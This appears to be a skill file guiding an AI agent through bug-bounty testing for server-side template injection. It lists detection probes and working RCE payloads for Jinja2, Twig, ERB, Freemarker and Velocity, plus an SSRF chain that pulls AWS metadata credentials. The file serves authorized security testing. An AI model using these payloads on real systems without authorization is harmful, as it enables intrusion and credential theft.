---
name: hunt-ssti
description: "TRIGGER — user input is composed into a string before server-side template rendering (email templates, PDF/report generators, CMS preview, error pages)… SKIP — cases owned by hunt-nodejs, hunt-rce go there."
routing: "TRIGGER — user input is composed into a string before server-side template rendering (email templates, PDF/report generators, CMS preview, error pages); a `{{7*7}}`/`${7*7}` probe returns `49` or an engine-specific error. SKIP — hunt-nodejs once the confirmed engine is EJS/Pug/Handlebars on a Node stack (log there for stack-specific escalation); hunt-rce once an engine-specific RCE gadget is confirmed and the work is proving code execution."
---

## 14. SSTI — SERVER-SIDE TEMPLATE INJECTION
> Easy to detect, high payout ($2K–$8K). Direct path to RCE.

### Detection Payloads (try all)
```
{{7*7}}          → 49 = Jinja2 / Twig
${7*7}           → 49 = Freemarker / Velocity / Mako (all use ${...})
<%= 7*7 %>       → 49 = ERB (Ruby)
*{7*7}           → 49 = Spring Thymeleaf
{{7*'7'}}        → 7777777 = Jinja2 (Python string repetition); 49 = Twig (numeric coercion of '7'). Differentiates Jinja2 from Twig.
```

### RCE Payloads

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Twig (PHP/Symfony):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**ERB (Ruby):**
```ruby
<%= `id` %>
```

### Where to Test
```
Name/bio/description fields, email templates, invoice name, PDF generators,
URL path parameters, search queries reflected in results, HTTP headers reflected
```

**Before the math probes:** `cbh reflect-map <url> --param <name>` (2 GETs, RequestBroker-paced) shows where the input lands and lists `ssti_delimiters_raw` per occurrence — which of `{{ }}`, `${ }`, `<% %>`, `#{ }` come back unencoded. Send only the families whose delimiters survive; a delimiter that comes back HTML-encoded or stripped will never evaluate there. A reflection the map does not see (rendered later: email, PDF) still needs the blind probes above.

---

## Related Skills & Chains

- **`hunt-rce`** — SSTI is the easiest path to RCE on Python/Ruby/PHP/Java stacks because the template language already exposes the runtime. Chain primitive: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` or Freemarker `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` → unauthenticated RCE as the rendering worker. Always escalate fingerprint → class-walker → cmd exec.
- **`hunt-xss`** — When the template engine sandboxes the runtime (or you only get the rendered output back as HTML), the same `{{7*7}}` reflection often still yields stored XSS. Chain primitive: sandboxed Jinja2 SSTI without escapes → inject `<script>` into rendered email template → stored XSS hitting every recipient who views the message.
- **`hunt-ssrf`** — Template engines often expose URL fetchers/filters before they expose the runtime, giving you SSRF before RCE. Chain primitive: Twig `{{ include('http://169.254.169.254/latest/meta-data/iam/security-credentials/') }}` or Jinja2 with `url_for`/custom filters → AWS metadata exfil → cloud creds.
- **`hunt-file-upload`** — Office docs, SVGs, and email templates uploaded by the user are common SSTI surfaces (the server re-renders them). Chain primitive: upload a DOCX whose `word/document.xml` contains `${T(java.lang.Runtime).getRuntime().exec("id")}` to a Velocity/Freemarker-driven mail-merge → RCE.
- **`security-arsenal`** — Reach for the engine-specific escape payload tree: Jinja2 class-walker variants (`__subclasses__()[N]` index hunting), Twig `_self.env` registerUndefinedFilterCallback, Freemarker `?new()` Execute, ERB backticks, Velocity `$class.inspect`, Smarty `{php}...{/php}`, plus the WAF-bypass variants (`{{request|attr('application')|...}}`, Unicode escapes, `{%print(...)%}`).
- **`triage-validation`** — Apply the Pre-Severity Gate before claiming Critical RCE. A `{{7*7}} → 49` reflection inside a sandboxed engine (e.g., Twig sandbox mode, Jinja2 SandboxedEnvironment with no escape) is Medium SSTI, not Critical RCE. Prove `id`/OOB DNS callback with a unique marker before writing the report.

### Error-based and boolean-error SSTI — "Successful Errors" (Korchagin, #1 in PortSwigger's Top 10 web hacking techniques of 2025)
- **Signal:** `{{7*7}}` never renders back, but errors are visible (stack trace, framework
  error page) or the status flips 200/500 on template syntax. Blind rendering with error
  output is the common case on email/PDF/report templates.
- **Error-based probe:** make the runtime put a *computed* value into its own error message —
  the value `cbh49` appears only if `7*7` was evaluated. Shapes from the research, with the
  command replaced by arithmetic:
  - Jinja2: `{{ cycler.__init__.__globals__.__builtins__.getattr("", "cbh"~(7*7)) }}`
  - Freemarker: `${ ("cbh"+(7*7))?new() }`
  - SpEL: `"".getClass().forName('java.lang.Integer').valueOf('cbh'+(7*7))`
  - Node: `require("cbh"+(7*7))`
- **Boolean-error probe:** a condition that raises only when false, e.g. Jinja2/Python
  `{{ 1/(7*7==49) }}` versus `{{ 1/(7*7==48) }}`. The research compares code, length and
  attributes against a stable baseline and wants variance within 5%.
- **Proof:** `cbh49` inside the error text (the research prefixes output to avoid false
  matches), or two true/false pairs that both behave as predicted. Command output is the
  RCE step: that belongs to hunt-rce, not here. Payloads for both modes are in SSTImap ≥ 1.3.0.
- **Source:** github.com/vladko312/Research_Successful_Errors (report v1.1, 2026-02-22).
